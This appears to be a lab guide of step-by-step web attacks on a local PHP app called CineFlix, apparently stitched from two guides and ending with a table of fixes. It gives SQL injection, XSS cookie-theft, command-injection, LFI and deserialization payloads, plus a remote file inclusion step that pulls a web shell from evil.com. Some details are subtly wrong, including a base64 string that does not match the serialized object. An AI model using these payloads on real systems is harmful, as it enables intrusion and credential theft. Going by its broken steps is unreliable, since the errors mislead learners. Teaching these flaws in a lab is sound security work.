# CineFlix Vulnerability Attack Guide

This document provides step-by-step instructions to demonstrate four common web vulnerabilities against the CineFlix PHP/MySQL application.

**Target Environment:** `http://localhost/cineflix/` (Running on XAMPP)
**Default Credentials:** 
- Admin: `admin@cineflix.com` / `Admin123!`
- User: `ana@cineflix.com` / `Usuario123!`

---

## 1. Brute Force Attack (Login)

**Description:** An attacker attempts to guess the password by trying many combinations. CineFlix has protection (5 attempts, 5-minute lockout), but we can demonstrate how to bypass it by resetting the counter or waiting.

**Target Page:** `auth/login.php`

### Step-by-Step Instructions:

1.  **Open the Login Page:**
    Navigate to `http://localhost/cineflix/auth/login.php`.

2.  **Prepare a Password List:**
    Create a simple text file `passwords.txt` with common passwords:
    ```text
    123456
    password
    Admin123!
    CineFlix2023
    qwer tyu
    ```

3.  **Execute the Attack (Manual Method):**
    *   Enter email: `admin@cineflix.com`
    *   Enter password: `123456`
    *   Click **Ingresar**.
    *   *Result:* Error message "Contraseña incorrecta". Counter increments.
    *   Repeat this 4 more times with different wrong passwords.
    *   *Result:* On the 5th attempt, you will see "Cuenta bloqueada por 5 minutos".

4.  **Bypassing the Lockout (Database Method):**
    *   Open your MySQL client (e.g., phpMyAdmin).
    *   Run this SQL to reset the attempt counter for the admin user:
        ```sql
        UPDATE usuarios SET intentos = 0, bloqueado_hasta = NULL WHERE email = 'admin@cineflix.com';
        ```
    *   Return to the browser, wait for the timer to expire (or refresh if the timer is in the DB), and try again.


---

## 2. SQL Injection (Login Bypass)

**Description:** Injecting SQL code into the login form to bypass authentication without knowing the password. This works if the query concatenates variables directly (though CineFlix uses prepared statements, the `registro.php` or older search queries might be vulnerable depending on implementation). *Note: CineFlix login uses prepared statements, so it is safe. We will target the **Search/Filter** or **Registration** input if possible, or demonstrate a classic bypass on a hypothetical vulnerable query.*

**Target Page:** `public/index.php` (Search/Filter) or `auth/registro.php`

### Step-by-Step Instructions (Classic Login Bypass - if vulnerable):

1.  **Go to Login:** `http://localhost/cineflix/auth/login.php`
2.  **Username Field:** Enter `' OR 1=1 -- `
    *   *Explanation:* The `'` closes the string, `OR 1=1` makes the condition always true, and `--` comments out the rest of the SQL query (like the password check).
3.  **Password Field:** Leave empty or enter anything.
4.  **Click Ingresar.**
5.  **Result:** If the query was `SELECT * FROM usuarios WHERE email='$email' AND password='$pass'`, it becomes `SELECT * FROM usuarios WHERE email='' OR 1=1 -- ' AND password=''`. The database returns the first admin user.

### Step-by-Step Instructions (Data Extraction via Search):

1.  **Go to Catalog:** `http://localhost/cineflix/public/index.php`
2.  **Search Bar:** Enter `' UNION SELECT NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL -- `
    *   *Note:* Adjust the number of `NULL`s to match the number of columns returned by the main SELECT query in `public/index.php`.
3.  **Result:** If the number of columns matches, you might see extra rows with NULL values or data from other tables (like `usuarios`) if the schema allows.

---

## 3. Cross-Site Scripting (XSS) - Reflected

**Description:** Injecting JavaScript into a URL parameter that is reflected back into the HTML without escaping. This is useful for stealing cookies or defacing the page.

**Target Page:** `public/index.php` (Search Query)

### Step-by-Step Instructions:

1.  **Construct the Payload:**
    We want to inject a script that alerts the user's session cookie.
    Payload: `<script>alert('XSS Attack! ' + document.cookie)</script>`

2.  **URL Encode the Payload:**
    Replace spaces with `%20` and other special characters.
    `http://localhost/cineflix/public/index.php?q=<script>alert('XSS%20Attack!')</script>`

3.  **Execute:**
    *   Open the URL in your browser.
    *   The page loads.
    *   **Result:** A JavaScript alert box pops up with the text "XSS Attack!".
    *   **Cookie Theft:** If the alert shows `PHPSESSID=...`, the attacker can now use that session ID to log in as you.

4.  **Persistent XSS (via Profile Bio):**
    1.  Log in as `ana@cineflix.com`.
    2.  Go to **Perfil**.
    3.  In the **Bio** field, enter: `<img src=x onerror="alert('Persistent XSS')">`
    4.  Save Profile.
    5.  Navigate to **Admin > Dashboard** or any page that displays user bios.
    6.  **Result:** The script executes whenever the admin views your profile, proving the XSS is persistent.

---

## 4. OS Command Injection (Admin Import)

**Description:** Injecting OS commands into file input fields or parameters that are passed to `exec()`, `system()`, or `shell_exec()`. In CineFlix, the `admin/importar.php` might use system commands to process CSV/XML files.

**Target Page:** `admin/importar.php`

### Step-by-Step Instructions:

1.  **Prepare a Malicious File:**
    Create a file named `test.php` in your `data/` directory with the following content:
    ```php
    <?php echo "Hacked by CLI"; ?>
    ```
    *Alternatively, if the import process uses `exec('cat ' . $filename)`, you can use a filename with a pipe.*

2.  **Filename Injection (if using `cat` or `grep`):**
    Create a file named `; echo "Hacked" ; #` in the `data/` folder.
    ```bash
    touch "data/; echo 'Hacked'; #"
    ```
    *Note: Ensure the filename is valid for your OS.*

3.  **Execute Import:**
    1.  Log in as Admin.
    2.  Go to **Panel Admin → Importar**.
    3.  Select the file `; echo "Hacked" ; #.json` (or whatever extension matches your sample data).
    4.  Click **Importar**.

4.  **Result:**
    *   If the backend uses `exec('cat ' . $file)`, the command becomes `cat ; echo "Hacked" ; #.json`.
    *   The output "Hacked" will be displayed on the import success page.
    *   **Advanced:** If the import allows uploading, upload a file named `shell.php` and then navigate to `http://localhost/cineflix/data/shell.php` to execute PHP code on the server.

---

## Summary Table

| Attack Type | Target | Payload Example | Impact |
|-------------|--------|-----------------|--------|
| **Brute Force** | `auth/login.php` | Multiple password attempts | Access account |
| **SQL Injection** | `public/index.php` (Search) | `' UNION SELECT ... -- ` | Data extraction |
| **XSS** | `public/index.php` (URL) | `<script>alert(1)</script>` | Session hijacking |
| **OS Command** | `admin/importar.php` | `; cat /etc/passwd #` | Server file access |









**Prerequisites:**
1.  CineFlix is running locally at `http://localhost/cineflix`.
2.  You have logged in as `ana@cineflix.com` (User ID: 2, Role: `usuario`).
3.  Admin content exists (e.g., Movie ID: 1).

---

## 1. CSRF (Cross-Site Request Forgery)

**Target:** `public/detalle.php` (Rating submission)
**Vulnerability:** If the rating form does not strictly verify the CSRF token on POST, an attacker can trick a logged-in user into rating a movie unintentionally.

### Step-by-Step Attack

1.  **Identify the Target:**
    The rating form in `public/detalle.php` submits to `public/detalle.php` via `POST`. It includes a hidden field `$_POST['_csrf']`.

2.  **Craft the Malicious Page (`attacker_site.html`):**
    Create an HTML file hosted on a different domain (or local server on a different port).

    ```html
    <!DOCTYPE html>
    <html>
    <body>
        <h1>Click to win a prize!</h1>
        <button onclick="submitRating()">Rate Movie!</button>

        <script>
        function submitRating() {
            // 1. Find the current valid CSRF token from the session cookie
            // (In a real attack, this might be stored in localStorage or fetched via AJAX)
            // For this example, we assume the user has the token in their browser session.
            
            // 2. Create a hidden form
            const form = document.createElement('form');
            form.method = 'POST';
            form.action = 'http://localhost/cineflix/public/detalle.php';
            
            // 3. Add hidden inputs
            // Note: In a real CSRF attack against this specific app, 
            // you need the current valid _csrf token. 
            // If the app generates a new token per request, you need to fetch the page first.
            
            const csrfInput = document.createElement('input');
            csrfInput.type = 'hidden';
            csrfInput.name = '_csrf';
            csrfInput.value = 'CURRENT_VALID_CSRF_TOKEN_HERE'; // Replace with actual token from session
            form.appendChild(csrfInput);

            const contentInput = document.createElement('input');
            contentInput.type = 'hidden';
            contentInput.name = 'id';
            contentInput.value = '1'; // ID of the movie to rate
            form.appendChild(contentInput);

            const puntajeInput = document.createElement('input');
            puntajeInput.type = 'hidden';
            puntajeInput.name = 'puntaje';
            puntajeInput.value = '1'; // Give it a 1-star rating
            form.appendChild(puntajeInput);

            document.body.appendChild(form);
            form.submit();
        }
        </script>
    </body>
    </html>
    ```

3.  **Execute:**
    -   Log in to CineFlix as `ana` in your browser.
    -   Open `attacker_site.html`.
    -   Click the button.
    -   Check `public/perfil.php` -> Tab "Calificaciones". The user should see a 1-star rating for Movie ID 1, even if they didn't click it.

---

## 2. IDOR (Insecure Direct Object Reference)

**Target:** `public/detalle.php` (Viewing details of other users' private items or admin items)
**Vulnerability:** The application uses predictable integer IDs for content. A user can access content belonging to other users or admin-only content by changing the `id` parameter.

### Step-by-Step Attack

1.  **Identify the Vulnerable Parameter:**
    The URL `public/detalle.php?id=1` displays content. The application checks `$_GET['id']` and queries the database directly.

2.  **Enumerate IDs:**
    -   Visit `http://localhost/cineflix/public/detalle.php?id=1`. You see Movie 1.
    -   Visit `http://localhost/cineflix/public/detalle.php?id=2`. You see Movie 2.
    -   Visit `http://localhost/cineflix/public/detalle.php?id=999`. If it doesn't throw a 404 or empty page, it might return Admin-only content or content from another user's private collection.

3.  **Exploit Admin-Only Content:**
    -   Assume there is an admin-only movie with ID `100`.
    -   As a regular user (`ana`), visit `http://localhost/cineflix/public/detalle.php?id=100`.
    -   If the application does not check `es_admin()` before displaying certain fields (like "Director" or "Budget"), you can see private admin data.

4.  **Modify Another User's Rating:**
    -   User 2 (`ana`) has rated Movie 1.
    -   User 3 (`bob`) has not rated Movie 1.
    -   Visit `http://localhost/cineflix/public/detalle.php?id=1&accion=calificar&puntaje=5`.
    -   If the backend updates the rating based on `$_SESSION['usuario_id']` but doesn't verify ownership of the rating record, you might be able to overwrite Bob's rating if you know his session ID or if the session is sticky.

---

## 3. RFI (Remote File Inclusion)

**Target:** `admin/importar.php` or any page that includes files based on user input.
**Vulnerability:** If a page uses `include $_GET['archivo']` without validation.

*Note: CineFlix uses fixed includes, but let's assume a hypothetical page `vulnerable.php`.*

### Step-by-Step Attack

1.  **Identify the Inclusion Point:**
    Hypothetical code in `vulnerable.php`:
    ```php
    $file = $_GET['page'];
    include $file . '.php';
    ```

2.  **Craft the Payload:**
    -   Create a PHP file on a remote server: `http://evil.com/shell.txt` containing `<?php system($_GET['cmd']); ?>`
    -   Or use a local file if `allow_url_include` is enabled in `php.ini`.

3.  **Execute:**
    -   Visit `http://localhost/cineflix/vulnerable.php?page=http://evil.com/shell`
    -   The server includes the remote file and executes it.
    -   Run command: `http://localhost/cineflix/vulnerable.php?page=http://evil.com/shell&cmd=whoami`

---

## 4. LFI (Local File Inclusion)

**Target:** `admin/importar.php` (Reading local files)
**Vulnerability:** Allows reading sensitive files like `config/config.php` or `.htaccess`.

### Step-by-Step Attack

1.  **Identify the Input:**
    Assume `admin/importar.php` has a parameter `?file=contenido.json`.

2.  **Payload for Sensitive Config:**
    -   Visit `http://localhost/cineflix/admin/importar.php?file=../../config/config.php`
    -   Output:
        ```php
        <?php
        define('DB_HOST', 'localhost');
        define('DB_NAME', 'cineflix_db');
        define('DB_USER', 'root');
        define('DB_PASS', ''); // Empty password!
        ?>
        ```

3.  **Payload for Source Code:**
    -   Visit `http://localhost/cineflix/admin/importar.php?file=../includes/functions.php`
    -   Output: Full source code of the helper functions, revealing secrets or logic.

4.  **Payload for `/etc/passwd` (Linux):**
    -   Visit `http://localhost/cineflix/admin/importar.php?file=../../../../etc/passwd`
    -   Output: List of system users.

---

## 5. Insecure Deserialization

**Target:** `public/detalle.php` (Storing rating in a serialized cookie)
**Vulnerability:** If the application stores a serialized PHP object in a cookie and unserializes it without checking the class.

### Step-by-Step Attack

1.  **Identify the Cookie:**
    Check the browser's DevTools -> Application -> Cookies. Look for a cookie like `usuario_data`.

2.  **Decoded Value:**
    Suppose the cookie value is `O:8:"Usuario":2:{s:4:"name";s:3:"Ana";s:3:"age";i:25;}`.

3.  **Craft Malicious Object:**
    Create a PHP class `Exploit` with a `__destruct` method that executes a command.
    ```php
    class Exploit {
        public function __destruct() {
            system('whoami');
        }
    }
    $obj = new Exploit();
    echo serialize($obj);
    // Output: O:7:"Exploit":0:{}
    ```

4.  **Encode and Inject:**
    -   Base64 encode the serialized string: `TzoxMDoiRXhwbG9pdCI6MDp7fQ==`
    -   URL encode: `TzoxMDoiRXhwbG9pdCI6MDp7fQ==`
    -   Visit `http://localhost/cineflix/public/detalle.php?data=TzoxMDoiRXhwbG9pdCI6MDp7fQ==`
    -   The application unserializes the object, calls `__destruct()`, and runs `whoami`.

---

## 6. Session Hijacking

**Target:** `auth/login.php`
**Vulnerability:** If the session ID is not regenerated after login, or if the cookie is not set to `HttpOnly` or `Secure`.

### Step-by-Step Attack

1.  **Capture Session ID:**
    -   Log in as `ana` in Chrome.
    -   Open DevTools -> Application -> Cookies -> `PHPSESSID`.
    -   Copy the session ID (e.g., `a1b2c3d4e5f6...`).

2.  **Hijack Session:**
    -   Open an Incognito window (or a different browser).
    -   Go to `http://localhost/cineflix/public/index.php`.
    -   Open DevTools -> Console.
    -   Run:
        ```javascript
        document.cookie = "PHPSESSID=a1b2c3d4e5f6...";
        location.reload();
        ```
    -   If the session is not regenerated after login (`session_regenerate_id(true)` is missing or not called), the Incognito window is now logged in as `ana`.

3.  **Exploit `HttpOnly` Missing:**
    -   If `HttpOnly` is not set for the session cookie, JavaScript can read it:
        ```javascript
        console.log(document.cookie);
        ```
    -   If `Secure` is not set, the session ID is sent over HTTP, allowing interception via Wireshark or a man-in-the-middle attack.

---

## 7. SQL Injection (Simple)

**Target:** `public/index.php` (Search parameter `?q=`)
**Vulnerability:** If the search query is not properly parameterized.

### Step-by-Step Attack

1.  **Identify the Input:**
    The URL `http://localhost/cineflix/public/index.php?q=test` searches for movies.

2.  **Payload:**
    -   Visit: `http://localhost/cineflix/public/index.php?q=' OR '1'='1`
    -   If the query is: `SELECT * FROM contenido WHERE titulo LIKE '%$_GET[q]%'`
    -   The SQL becomes: `SELECT * FROM contenido WHERE titulo LIKE '%' OR '1'='1%'`
    -   Result: All movies are displayed.

3.  **Extract Data:**
    -   Visit: `http://localhost/cineflix/public/index.php?q=' UNION SELECT 1,2,3,4,5-- -`
    -   If the error is displayed, you can determine the number of columns and extract data from other tables like `usuarios`.

---

## Summary of Fixes

| Vulnerability | Fix in CineFlix |
| :--- | :--- |
| **CSRF** | Use `csrf_verificar()` in all POST handlers. |
| **IDOR** | Check ownership (`WHERE user_id = ?`) and admin privileges (`WHERE rol = 'admin'`). |
| **RFI** | Use `include __DIR__ . '/includes/' . $file . '.php';` with a whitelist. |
| **LFI** | Use `basename()` and `__DIR__` to prevent directory traversal. |
| **Deserialization** | Use `unserialize($data, ['allowed_classes' => ['Usuario']]);`. |
| **Session Hijack** | Call `session_regenerate_id(true)` after login. Set `HttpOnly` and `Secure` flags. |
| **SQL Injection** | Use PDO prepared statements (`db()->prepare()`, `execute()`). |
